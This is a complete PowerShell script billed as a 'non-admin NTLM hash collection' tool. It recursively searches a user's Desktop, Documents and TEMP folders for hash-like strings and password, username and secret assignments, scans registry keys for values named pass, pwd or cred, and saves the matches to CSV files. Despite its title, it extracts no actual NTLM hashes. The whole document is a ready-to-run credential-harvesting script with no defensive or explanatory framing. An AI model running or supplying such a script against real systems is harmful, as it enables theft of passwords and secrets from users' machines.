# Minimal NTLM Hash Collection Script (Non-Admin)
# Save as: Get-NTLM-Minimal.ps1

param(
    [string]$OutputPath = ".\NTLM_Results"
)

# Create output directory
New-Item -ItemType Directory -Path $OutputPath -Force | Out-Null
Write-Host "[+] Output directory: $OutputPath" -ForegroundColor Green

# Function to search for credentials in files
function Search-Files {
    $results = @()
    $patterns = @(
        "[0-9a-f]{32}",
        "(password|pwd|pass)=[^`"\s]+",
        "username.*=.*",
        "secret.*=.*"
    )
    
    $paths = @("$env:USERPROFILE\Desktop", "$env:USERPROFILE\Documents", "$env:TEMP")
    
    foreach ($path in $paths) {
        if (Test-Path $path) {
            Write-Host "[*] Searching: $path" -ForegroundColor Gray
            foreach ($pattern in $patterns) {
                try {
                    Get-ChildItem -Path $path -Recurse -Include *.txt, *.xml, *.config -ErrorAction SilentlyContinue |
                    Select-String -Pattern $pattern -ErrorAction SilentlyContinue |
                    ForEach-Object {
                        $results += [PSCustomObject]@{
                            File = $_.Path
                            Line = $_.LineNumber
                            Match = $_.Matches.Value
                        }
                    }
                } catch {}
            }
        }
    }
    return $results
}

# Function to check registry
function Check-Registry {
    $results = @()
    $paths = @(
        "HKCU:\Software\Microsoft\Windows\CurrentVersion\Internet Settings",
        "HKCU:\Software\Microsoft\Terminal Server Client\Servers"
    )
    
    foreach ($path in $paths) {
        if (Test-Path $path) {
            try {
                Get-Item $path -ErrorAction SilentlyContinue | 
                Get-ItemProperty -ErrorAction SilentlyContinue |
                ForEach-Object {
                    $_.PSObject.Properties | ForEach-Object {
                        if ($_.Value -and $_.Name -match "(pass|pwd|cred)") {
                            $results += [PSCustomObject]@{
                                Path = $path
                                Key = $_.Name
                                Value = $_.Value
                            }
                        }
                    }
                }
            } catch {}
        }
    }
    return $results
}

# Main execution
Write-Host "=== NTLM Hash Collection (Minimal) ===" -ForegroundColor Cyan

$fileResults = Search-Files
$regResults = Check-Registry

# Save results
if ($fileResults) {
    $fileResults | Export-Csv -Path "$OutputPath\File_Findings.csv" -NoTypeInformation
    Write-Host "[+] File findings saved" -ForegroundColor Green
}

if ($regResults) {
    $regResults | Export-Csv -Path "$OutputPath\Registry_Findings.csv" -NoTypeInformation
    Write-Host "[+] Registry findings saved" -ForegroundColor Green
}

Write-Host "`n=== Complete ===" -ForegroundColor Cyan
Write-Host "Files found: $($fileResults.Count)" -ForegroundColor Yellow
Write-Host "Registry entries: $($regResults.Count)" -ForegroundColor Yellow